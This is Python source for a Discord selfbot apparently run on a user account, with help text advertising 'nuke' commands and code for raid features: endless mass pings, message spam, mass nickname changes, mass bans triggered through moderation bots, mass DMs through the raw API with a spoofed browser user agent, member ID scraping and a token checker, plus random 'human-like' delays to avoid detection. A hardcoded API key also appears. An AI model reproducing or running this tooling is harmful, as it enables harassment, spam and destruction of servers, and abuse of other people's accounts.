⧎ {prefix}nuketoken (token) = Nukes token  
⧎ {prefix}renamechannels (channelname)= Renames channels 
⧎ {prefix}deleteguild = Deletes the server   
⧎ {prefix}nuketoggle = Turns nuke mode on and off   
⧎ {prefix}updateroles (perm) = Update permissions for all roles  
⧎ {prefix}categoryspam (number)= Create a specified number of categories  
⧎ {prefix}topics = Change the topic of all text channels  
⧎ {prefix}slowmode = Sets slowmode for all text channels  
⧎ {prefix}massnsfw = Toggles NSFW on in all channels  
⧎ {prefix}channelreset = Resets all channel perms  
⧎ {prefix}webhookdel = Deletes all server webhooks  
⧎ {prefix}massmute = Mutes all users in the voice channels            
⧎ {prefix}massunmute = Unmute all users in all voice channels  
⧎ {prefix}massdeafen = Deafen all users in all voice channels  
⧎ {prefix}massundeafen = Undeafen all users in all voice channels                                    
⧎ {prefix}massmove (channel) = Moves all users to a specific channel  
⧎ {prefix}channelhide = Hide all text channels from the @everyone role  
⧎ {prefix}nukeoff = Disables nuke mode
```
""")

help4 = (f"""
```diff
──────────> FUN CMDS <──────────
⧎ {prefix}remindme (time) (message) = Set a reminder
⧎ {prefix}roll (sides) = Rolls a dice with a specified number of sides
⧎ {prefix}coinflip = Flips a coin
⧎ {prefix}trivia = Asks a random trivia question
⧎ {prefix}hangman = Starts a game of Hangman
⧎ {prefix}guessnumber (number) = Guess a number between 1 and 100
⧎ {prefix}wordguess = Guess the word from scrambled letters
⧎ {prefix}rps (choice) = Play Rock-Paper-Scissors
⧎ {prefix}triviaquit = Starts a trivia quiz with multiple-choice questions
⧎ {prefix}whodunnit = A simple 'whodunnit' game
⧎ {prefix}battle (opponent) = Simulate a battle between two users
⧎ {prefix}lotto = Play a lottery
⧎ {prefix}quiz = Start a quiz game
⧎ {prefix}mysterybox = Opens a mysterybox
⧎ {prefix}randomfact = Gives a random fact
⧎ {prefix}fortune = Gives a random fortune
⧎ {prefix}8ball (question) = Give a random answer
⧎ {prefix}addresponse (response) = Add a custom response to the 8ball
⧎ {prefix}stats = Display statistics about 8ball usage
⧎ {prefix}hypesquad = Change HypeSquad house
⧎ {prefix}passwordgen (number of characters)= Generates a random password
⧎ {prefix}funfact = Provides a random fact
⧎ {prefix}quote = List of quotes
⧎ {prefix}randomemoji = Sends a custom random emoji
```
""")

logo = (f"""some funny asci text (at some point)
""")

os.system('cls' if os.name == 'nt' else 'clear')
print(f"Loading...")
os.system('cls' if os.name == 'nt' else 'clear')
print(menu)




### /// PRESENCE \\\ ###
@vx.event
async def on_ready():
    await vx.change_presence(activity=discord.Streaming(name="SB || Made by Zynix", url="https://watchpeoplehacked.vercel.app/"))


### /// BASIC CMDS \\\ ###
@vx.command() 
async def help(ctx):
    await ctx.message.delete()
    await ctx.send(f"{help1}",delete_after=25) 
    await ctx.send(f"{help2}",delete_after=25) 
    await ctx.send(f"{help3}",delete_after=25)
    await ctx.send(f"{help4}",delete_after=25)  


@vx.command()
async def ghost(ctx): 
    await ctx.message.delete()
    await ctx.send(f"```arm\nCheck the terminal.```")
    await ctx.message.delete()
    password = input(f"{C.CYAN}Enter your password:{C.GREEN}")
    with open('Images/transparent.png', 'rb') as f:
        try:
            await vx.user.edit(password=password, username="ٴٴٴٴ", avatar=f.read())
        except discord.HTTPException as e:
            await ctx.send(f"{C.RED}An error occured:{C.LIGHTRED_EX} {e}")

@vx.command('adminservers')
async def serverperms(ctx): 
    await ctx.message.delete()
    
    admins = []
    bots = []
    kicks = []
    bans = []
    
    for guild in ctx.bot.guilds:
        if guild.me.guild_permissions.administrator:
            admins.append(f"{discord.utils.escape_markdown(guild.name)} ({guild.id})")
        if guild.me.guild_permissions.manage_guild and not guild.me.guild_permissions.administrator:
            bots.append(f"{discord.utils.escape_markdown(guild.name)} ({guild.id})")
        if guild.me.guild_permissions.ban_members and not guild.me.guild_permissions.administrator:
            bans.append(f"{discord.utils.escape_markdown(guild.name)} ({guild.id})")
        if guild.me.guild_permissions.kick_members and not guild.me.guild_permissions.administrator:
            kicks.append(f"{discord.utils.escape_markdown(guild.name)} ({guild.id})")
    
    perminfo = (
        f"```arm\n"
        f"Admin perms servers:\n" + (', '.join(admins) if admins else 'None') + "\n\n"
        f"Ban perms servers:\n" + (', '.join(bans) if bans else 'None') + "\n\n"
        f"Kick perms servers:\n" + (', '.join(kicks) if kicks else 'None') + "\n\n"
        f"Add bot perms servers:\n" + (', '.join(bots) if bots else 'None') + "\n"
        f"```"
    )
    
    await ctx.send(perminfo)


@vx.command(aliases=['firstmsg', 'fm',  'first-message']) 
async def firstmessage(ctx, channel: discord.TextChannel=None): 
    await ctx.message.delete()
    if channel is None:
        channel = ctx.channel
    try:
        if isinstance(channel, discord.TextChannel):  
            first_message = (await channel.history(limit=1, oldest_first=True).flatten())[0]
            await ctx.send(f"First Message of {channel.mention} --> {first_message.jump_url}")
        elif isinstance(channel, discord.DMChannel):  
            first_message = (await ctx.channel.history(limit=1, oldest_first=True).flatten())[0]
            await ctx.send(f"First Message: {first_message.jump_url}")
    except Exception as e:
        await ctx.send(f"{C.RED}An error occured: {C.LIGHTRED_EX}{e}")



@vx.command(aliases=['si', 'sinfo', 'server'])
async def serverinfo(ctx, server_id: int = None): 
    await ctx.message.delete()
    
    if server_id:
        guild = discord.utils.get(ctx.bot.guilds, id=server_id)
        if not guild:
            await ctx.send("Server not found.")
            return
    else:
        guild = ctx.guild
    
    total_members = sum(1 for member in guild.members if not member.bot)
    total_bots = sum(1 for member in guild.members if member.bot)
    total_members += total_bots
    
    server_info = f"""\
```arm
✹ Server Name  ----▸  {guild.name}
✹ Server ID  ----▸  {guild.id}
✹ Server Owner  ----▸  {guild.owner}
✹ Server Region  ----▸  {guild.region}
✹ Verification Level  ----▸  {str(guild.verification_level).capitalize()}
✹ Created At  ----▸  {guild.created_at.strftime("%A, %d %B %Y, %I:%M %p UTC")}
✹ Total Members  ----▸  {total_members}
✹ Total Bots  ----▸  {total_bots}
✹ Total Channels  ----▸  {len(guild.channels)}
✹ Total Roles  ----▸  {len(guild.roles)}
```"""
    await ctx.send(server_info)



@vx.command(aliases=['whois']) 
async def userinfo(ctx, member: discord.Member): 
    await ctx.message.delete()

    roles = ", ".join([role.mention for role in member.roles if role.name != "@everyone"])

    status = str(member.status).capitalize()
    activity = f"{member.activity.name}" if member.activity else "None"
    if member.bot:
        user_type = "Bot"
    else:
        user_type = "User"

    user_info = f"""\
```arm
✹ User ID: {member.id}
✹ Nickname: {member.nick}
✹ Status: {status}
✹ Activity: {activity}
✹ Account Type: {user_type}
✹ Created at: {member.created_at.strftime("%A, %d %B %Y, %I:%M %p UTC")}
✹ Joined at: {member.joined_at.strftime("%A, %d %B %Y, %I:%M %p UTC")}
✹ Roles: {roles or "No roles"}
✹ Avatar: {member.avatar_url}
```
"""
    await ctx.send(user_info)


@vx.command(aliases = ['cc','clearchannel']) 
async def wipe(ctx):
    await ctx.message.delete()

    try:
        new_channel = await ctx.channel.clone()
        position = ctx.channel.position
        await ctx.channel.delete()
        await new_channel.edit(position=position)
        await new_channel.send("```Channel has been purged.```")
    except Exception as e:
        await ctx.send(f"Error occurred while clearing channel: {e}")


@vx.command(aliases = ['av']) 
async def avatar(ctx, member: discord.Member = None):
    if member is None:
       member = ctx.author

    avatar_url = member.avatar_url

    avatar_info = f"```arm\n{member.display_name}'s avatar:'''\n {avatar_url}"

    await ctx.send(avatar_info)


@vx.command(aliases = ['inviteinfo', 'ii'])
async def invite_info(ctx, invite_code: str):
    await ctx.message.delete()
    try:
        invite = await vx.fetch_invite(invite_code)
        
        guild_name = invite.guild.name if invite.guild else "Not available"
        channel_name = invite.channel.name if invite.channel else "Not available"
        inviter = str(invite.inviter) if invite.inviter else "Not available"
        uses = invite.uses if invite.uses is not None else "Not available"
        max_uses = invite.max_uses if invite.max_uses is not None else "Unlimited"
        max_age = invite.max_age if invite.max_age is not None else "Unlimited"
        temporary = "Yes" if invite.temporary else "No"
        created_at = invite.created_at.strftime("%Y-%m-%d %H:%M:%S") if invite.created_at else "Not available"
        
        if max_age != "Unlimited":
            expiration_date = invite.created_at + timedelta(seconds=invite.max_age)
            expiration_date_str = expiration_date.strftime("%Y-%m-%d %H:%M:%S")
        else:
            expiration_date_str = "Never"

        info = f"""
            ```arm
            Invite Information**\n"
            Code: {invite.code}\n"
            Guild: {guild_name}\n"
            Channel: {channel_name}\n"
            Inviter: {inviter}\n"
            Uses: {uses}\n"
            Max Uses: {max_uses}\n"
            Max Age: {max_age}\n"
            Temporary: {temporary}\n"
            Created At: {created_at}\n"
            Expiration Date: {expiration_date_str}\n"
            ```
            """
        await ctx.send(info)
    except discord.NotFound:
        await ctx.send("```arm\nInvite not found.```")
    except discord.HTTPException as e:
        await ctx.send(f"```arm\nAn error occurred: {e}```")


@vx.command(aliases =['guildinfo', 'gi'])
async def guild_info(ctx, guild_id: int):
    try:
        guild = vx.get_guild(guild_id)
        
        if guild is None:
            await ctx.send("```arm\nGuild not found.```")
            return

        owner = await vx.fetch_user(guild.owner_id)
        member_count = guild.member_count
        created_at = guild.created_at.strftime("%Y-%m-%d %H:%M:%S")
        
        info = (
            f"**Guild Information**\n"
            f"**Name:** {guild.name}\n"
            f"**ID:** {guild.id}\n"
            f"**Owner:** {owner}\n"
            f"**Member Count:** {member_count}\n"
            f"**Created At:** {created_at}\n"
            f"**Region:** {guild.region}\n"
            f"**Verification Level:** {guild.verification_level}\n"
            f"**Number of Roles:** {len(guild.roles)}\n"
            f"**Number of Channels:** {len(guild.channels)}\n"
        )
        await ctx.send(info)
    except discord.NotFound:
        await ctx.send("```arm\nGuild not found.```")
    except discord.HTTPException as e:
        await ctx.send(f"```arm\nAn error occurred: {e}```")
    except Exception as e:
        await ctx.send(f"```arm\nAn unexpected error occurred: {e}```")


@vx.command(aliases = ['ids']) 
async def scrape(ctx):
    await ctx.message.delete()
    await ctx.send(f"```arm\nCheck the terminal.```", delete_after=2)
    guild = ctx.guild
    await guild.chunk()
    print(f'Scraping members for guild: {guild.name} ({guild.id}) with {guild.member_count} members')
    member_ids = [member.id for member in guild.members]
    print(f'Member IDs: {" ".join(map(str, member_ids))}')
    print(f'Total member IDs: {len(member_ids)}')
    await ctx.message.delete()


@vx.command(aliases = ['af', 'accfriends', 'acceptf', 'friendsaccept'])
async def acceptfriends(ctx): 
    await ctx.message.delete()
    try:
        for relationship in vx.user.relationships:
            if relationship.type == discord.RelationshipType.incoming_request:
                await relationship.accept()
                print(f"{C.GREEN}Accepted friend request from {C.LIGHTCYAN_EX}{relationship.user.name}")
    except Exception as e:
        print(f"{C.RED}An error occurred: {C.LIGHTRED_EX}{e}")


@vx.command(aliases = ['if', 'friendsigonere', 'ignorefriendrequests', 'fi'])
async def ignorefriends(ctx): 
    await ctx.message.delete()
    try:
        for relationship in vx.user.relationships:
            if relationship.type == discord.RelationshipType.incoming_request:
                await relationship.delete()
                print(f"{C.GREEN}Ignored friend request from {C.LIGHTCYAN_EX}{relationship.user.name}")
    except Exception as e:
        print(f"{C.RED}An error occurred :{C.LIGHTRED_EX} {e}")


@vx.command(aliases = ['close', 'term', 'over', 'done'])
async def stop(ctx): # 13
    await ctx.send(f"```arm\nClosing script...```", delete_after = 2)
    await vx.close()


@vx.command(aliases = ['kgm', 'gckick', 'kickgc', 'gcend', 'removegc', 'gcremove', 'rg'])
async def kickgcmembers(ctx): 
    await ctx.message.delete()
    if isinstance(ctx.channel, discord.GroupChannel):
        try:
            for recipient in ctx.channel.recipients:
                await ctx.channel.remove_recipient(recipient)
                print(f"{C.GREEN}Kicked {C.CYAN}{recipient.name} {C.GREEN}from group chat")
            await ctx.send("```arm\nSuccessfully kicked all members from the group chat.```", delete_after = 2)
        except discord.Forbidden:
            await ctx.send("```arm\nMissing perms.```")
            print(f"{C.RED} Missing perms.")
        except Exception as e:
            await ctx.send(f"```arm\nAn error occured: {e}```")
            print(f"{C.RED}An error occured: {C.LIGHTRED_EX}{e}")
    else:
        await ctx.send("```arm\nThis command can only be used in a group chat.```")


@vx.command(aliases=["addroleall", "ar", "roleadd", "roleall"]) 
@commands.has_permissions(manage_roles=True)
async def addrole(ctx, role: discord.Role):
    for member in ctx.guild.members:
        try:
            await member.add_roles(role)
            print(f'{C.GREEN}Added role {C.YELLOW}{role.name}{C.GREEN} to {C.RED}{member.name}{C.RESET}')
        except discord.Forbidden:
            print(f'{C.RED}Failed to add role to {C.YELLOW}{member.name}{C.RESET}')
    await ctx.send(f"```arm\nRole {role.name} added to all members```", delete_after=10)

@vx.command(aliases=["removeroleall", "rr", "remrole", "roleremove"])
@commands.has_permissions(manage_roles=True)
async def removerole(ctx, role: discord.Role):
    for member in ctx.guild.members:
        try:
            await member.remove_roles(role)
            print(f'{C.GREEN}Removed role {C.YELLOW}{role.name}{C.GREEN} from {C.RED}{member.name}{C.RESET}')
        except discord.Forbidden:
            print(f'{C.RED}Failed to remove role from {C.YELLOW}{member.name}{C.RESET}')
    await ctx.send(f"```arm\nRole {role.name} removed from all members```", delete_after=10)


@vx.command(aliases=["latency", "ping"])
async def checklatency(ctx):
    latency = ctx.bot.latency * 1000  
    await ctx.send(f"```arm\nBot latency is {latency:.2f}ms```", delete_after=5)


@vx.command()
async def credits(ctx):
    await ctx.message.delete()
    await ctx.send(f"```arm/nCredits go to @qlxdz on discord  -  ID: 1151490471525359676```")

@vx.command()
async def wall(ctx):
    await ctx.message.delete()
    await ctx.send("ㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\n")
    await ctx.send("ㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\n")
    await ctx.send("ㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\nㅤ\n")


@vx.command(aliases=['giphy', 'tenor', 'searchgif'])
async def gif(ctx, *, query=None):
    await ctx.message.delete()
    api_key = "ldQeNHnpL3WcCxJE1uO8HTk17ICn8i34"
    base_url = "https://api.giphy.com/v1/gifs/"
    try:
        if query is None:
            response = requests.get(f"{base_url}random?api_key={api_key}&rating=R")
            data = response.json()
            gif_url = data['data'].get('url')
        else:
            response = requests.get(f"{base_url}search?api_key={api_key}&q={query}&limit=1&offset=0&rating=R&lang=en")
            data = response.json()
            gifs = data['data']
            if gifs:
                gif_url = gifs[0].get('url')
            else:
                gif_url = None
        if gif_url:
            await ctx.send(gif_url)
        else:
            await ctx.send(f"```arm\nNo GIF found.", delete_after = 2)
        print(f"{C.GREEN}Sent GIF: {C.YELLOW}{gif_url}{C.RESET}")
    except requests.RequestException as e:
        await ctx.send("An error occurred while fetching the GIF.")
        print(f"{C.RED}Error fetching GIF: {e}{C.RESET}")


@vx.command()
async def channelinfo(ctx, channel: discord.TextChannel = None):
    await ctx.message.delete()
    if channel is None:
        channel = ctx.channel

    embed = discord.Embed(title="Channel Info", color=discord.Color.blue())
    embed.add_field(name="Name", value=channel.name, inline=False)
    embed.add_field(name="ID", value=channel.id, inline=False)
    embed.add_field(name="Category", value=channel.category, inline=False)
    embed.add_field(name="Created At", value=channel.created_at.strftime("%Y-%m-%d %H:%M:%S"), inline=False)
    embed.add_field(name="Topic", value=channel.topic if channel.topic else "No topic", inline=False)
    await ctx.send(embed=embed, delete_after=5)


@vx.command()
async def roleinfo(ctx, role: discord.Role):
    await ctx.message.delete()
    embed = discord.Embed(title="Role Info", color=role.color)
    embed.add_field(name="Name", value=role.name, inline=False)
    embed.add_field(name="ID", value=role.id, inline=False)
    embed.add_field(name="Color", value=str(role.color), inline=False)
    embed.add_field(name="Mentionable", value=role.mentionable, inline=False)
    embed.add_field(name="Position", value=role.position, inline=False)
    embed.add_field(name="Permissions", value=", ".join([perm[0] for perm in role.permissions if perm[1]]), inline=False)
    embed.add_field(name="Created At", value=role.created_at.strftime("%Y-%m-%d %H:%M:%S"), inline=False)
    await ctx.send(embed=embed, delete_after=25)


@vx.command()
async def emojilist(ctx):
    await ctx.message.delete()
    emojis = [str(emoji) for emoji in ctx.guild.emojis]
    if emojis:
        await ctx.send(f"```arm\n{C.GREEN}Custom Emojis in {ctx.guild.name}:\n" + " ".join(emojis) + "```", delete_after=5)
    else:
        await ctx.send(f"```arm\n{C.RED}This server has no custom emojis.```", delete_after=5)

@vx.command(aliases=["leaveall", "lvs", "lguilds"])
async def leaveservers(ctx, confirm: str = None):
    await ctx.message.delete()
    
    if confirm != "confirm":
        await ctx.send(f"```arm\nAre you sure? Type {prefix}leaveservers confirm to leave all servers.```")
        return

    guilds = vx.guilds
    if not guilds:
        await ctx.send(f"```arm\nYou are not in any servers.```")
        return

    for guild in list(guilds):
        try:
            await guild.leave()
            print(f"{C.GREEN}Left server: {C.YELLOW}{guild.name} {C.RESET}({guild.id})")
            await asyncio.sleep(0.5) # Prevent rate limits
        except Exception as e:
            print(f"{C.RED}Failed to leave server {guild.name}: {e}")
    
    # The bot will likely disconnect from the current guild, so this might not send
    # but it's good practice to attempt it if still connected
    try:
        await ctx.send(f"```arm\nLeft {len(guilds)} servers.```")
    except:
        pass

@vx.command()
@commands.is_owner()  
async def checktoken(ctx, token: str):
    headers_bot = {
        'Authorization': f'Bot {token}'
    }
    headers_user = {
        'Authorization': f'Bearer {token}'  
    }
    boturl = 'https://discord.com/api/v10/users/@me'
    userurl = 'https://discord.com/api/v10/users/@me'
    try:
        response = requests.get(boturl, headers=headers_bot)
        if response.status_code == 200:
            await ctx.send(f"✅ The token is a valid bot token.")
            return
        response = requests.get(userurl, headers=headers_user)
        if response.status_code == 200:
            await ctx.send(f"✅ The token is a valid user token.")
        else:
            await ctx.send(f"❌ The token is invalid or unauthorized. Status Code: {response.status_code}")
    
    except Exception as e:
        await ctx.send(f"❌ An error occurred: {str(e)}")


### /// RAID CMDS \\\ ###

@vx.command(aliases=['pingall', 'pa', 'mp'])
async def massping(ctx):
    members = ctx.guild.members 
    for member in members:
        await ctx.send(f"<@{member.id}>")
        await asyncio.sleep(random.uniform(1.2, 3.8))  # Human-like variation

@vx.command(aliases = ['pa1'])
async def pingall1(ctx): 
    members = ctx.guild.members 
    with open("mass.txt", "w") as file:
        for member in members:
            file.write(f"<@{member.id}>")
    with open("mass.txt", "r") as file:
        global spam_flag
        mass = file.read()
        spam_flag = True
        while spam_flag:
            await ctx.send(mass)


@vx.command() 
async def spam(ctx, amount: int, *, msg): 
    await ctx.message.delete()

    try:
        for _ in range(amount):
            await ctx.send(msg)
        print(f"{C.YELLOW}{amount} {C.LIGHTRED_EX}messages have been sent.")
    except Exception as e:
        print(f"{C.RED}Failed to send messages due to rate limit: {e}")


@vx.command()
async def nickall(ctx, nickname=None): 
    await ctx.message.delete() 
    if nickname is None:
        await ctx.send(f"```arm\n Missing requirement.Check help message.```", delete_after = 3)
        return
    for user in list(ctx.guild.members):
        try:
            await user.edit(nick=nickname)
        except:
            pass

@vx.command(aliases = ['cb', 'dynoban', 'db'])
async def carlban(ctx): # 19
    await ctx.message.delete()
    for member in list(ctx.guild.members):
        message = await ctx.send("?ban " + member.mention)
        await message.delete()
        await asyncio.sleep(random.uniform(1.2, 3.8))  # Human-like variation

@vx.command() 
@commands.cooldown(1, 10, commands.BucketType.user) 
async def purge(ctx, amount: int = None): 
    if amount is None:
        await ctx.send("```arm\n- Amount is missing.```")
        await asyncio.sleep(random.uniform(1.2, 3.8))  # Human-like variation
        await deleted_message.delete()
        return
    
    await ctx.message.delete()
    channel = ctx.message.channel
    deleted_messages = 0
    async for message in channel.history(limit=amount):
        try:
            await message.delete()
            deleted_messages += 1
        except:
            pass
    
    deleted_message = await ctx.send(f"```arm\nDeleted {deleted_messages} message{'s' if deleted_messages != 1 else ''}.```")
    await asyncio.sleep(random.uniform(1.2, 3.8))  # Human-like variation
    await deleted_message.delete()

@vx.command()
@commands.cooldown(1, 13)
async def purgeall(ctx):
  async for message in ctx.message.channel.history(limit=None):
    try:
      await message.delete()
    except:
      pass
  print(f"{C.YELLOW}Purging...")        
  print(f"{C.GREEN}Purge completed!")  
  await ctx.send("```arm\nMasspurge has been completed.```", delete_after=2)


@vx.command()
async def sendall(ctx, *, message=None):
    await ctx.message.delete()
    if message is None:
        await ctx.send(f"```arm\n Missing requirement.Check help message.```")
        return
    try:
        channels = ctx.guild.text_channels
        for channel in channels:
            await channel.send(message)
    except Exception as e:
        await ctx.send(f"{C.RED}An error occured: {C.LIGHTRED_EX}{e}")


@vx.command(aliases=['dmfriends'])
async def friendsdm(ctx, message=None): 
    await ctx.message.delete()
    if message is None:
        await ctx.send(f"```arm\n Missing requirement.Check help message.```")
        return
    def getheaders(token=None):
        headers = {
                "Content-Type": "application/json",
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36'
        }
        if token:
            headers.update({"Authorization": token})
        return headers
    
    def friendsdm1(channels, Message):
        for channel in channels:
            for user in [x["username"]+"#"+x["discriminator"] for x in channel["recipients"]]:
                try:
                    requests.post(f'https://discord.com/api/v9/channels/'+channel['id']+'/messages', headers={'Authorization': token}, data={"content": f"{Message}"})
                    print(f"\nMessage sent to " + user)
                except:
                    pass
    processes = []
    channelIds = requests.get("https://discord.com/api/v9/users/@me/channels", headers=getheaders(token)).json()
    if not channelIds:
        print(f"{C.RED}No dms.")
        return
    for channel in [channelIds[i:i+3] for i in range(0, len(channelIds), 3)]:
        t = threading.Thread(target=friendsdm1, args=(channel, message))
        t.start()
        processes.append(t)
    for process in processes:
        process.join()

@vx.command(aliases=['lg'])
async def leavegcs(ctx): # 24
    await ctx.message.delete()
    left_gcs = []
    if isinstance(ctx.message.channel, discord.GroupChannel):
        left_gcs.append(ctx.message.channel.name)
        await ctx.message.channel.leave()
    left_gcs_str = "\n".join(left_gcs)
    num_left_gcs = len(left_gcs)
    print(f"{C.RED}Left group channels: ")
    print(C.BLUE + left_gcs_str)
    print(f"{C.YELLOW}Number of group channels left:{C.GREEN} {num_left_gcs}")


@vx.command(aliases = ['friendsblock', 'blockf',  'blockall'])
async def blockfriends(ctx): 
    blocked_count = 0
    for friend in ctx.author.friends:
        try:
            await friend.block()
            blocked_count += 1
            await ctx.send(f"Blocked {friend}.")
            await asyncio.sleep(random.uniform(1.2, 3.8))  # Human-like variation
        except discord.Forbidden:
            await ctx.send(f"Failed to block {friend} due to permission error.")
            print(f"{C.CYAN}Blocked {C.YELLOW}{blocked_count}{C.CYAN} users.")

@vx.command(aliases = ['ms', 'massreaction', 'reactall'])
async def massreact(ctx): 
    await ctx.message.delete()
    try:
        messages = await ctx.channel.history(limit=10).flatten()
        for message in messages:
            for emoji in emojis:
                await message.add_reaction(emoji)
        print(f"{C.GREEN}Added reactions {emojis} to the last 20 messages.")
    except discord.HTTPException as http_error:
        await ctx.send(f"{C.RED}Failed to add reactions due to an HTTP error: {C.LIGHTRED_EX}{http_error}")
        print(f"{C.RED}HTTP error occurred: {C.LIGHTRED_EX}{http_error}")
    except Exception as e:
        await ctx.send(f"{C.RED}An unexpected error occurred:{C.LIGHTRED_EX} {e}")
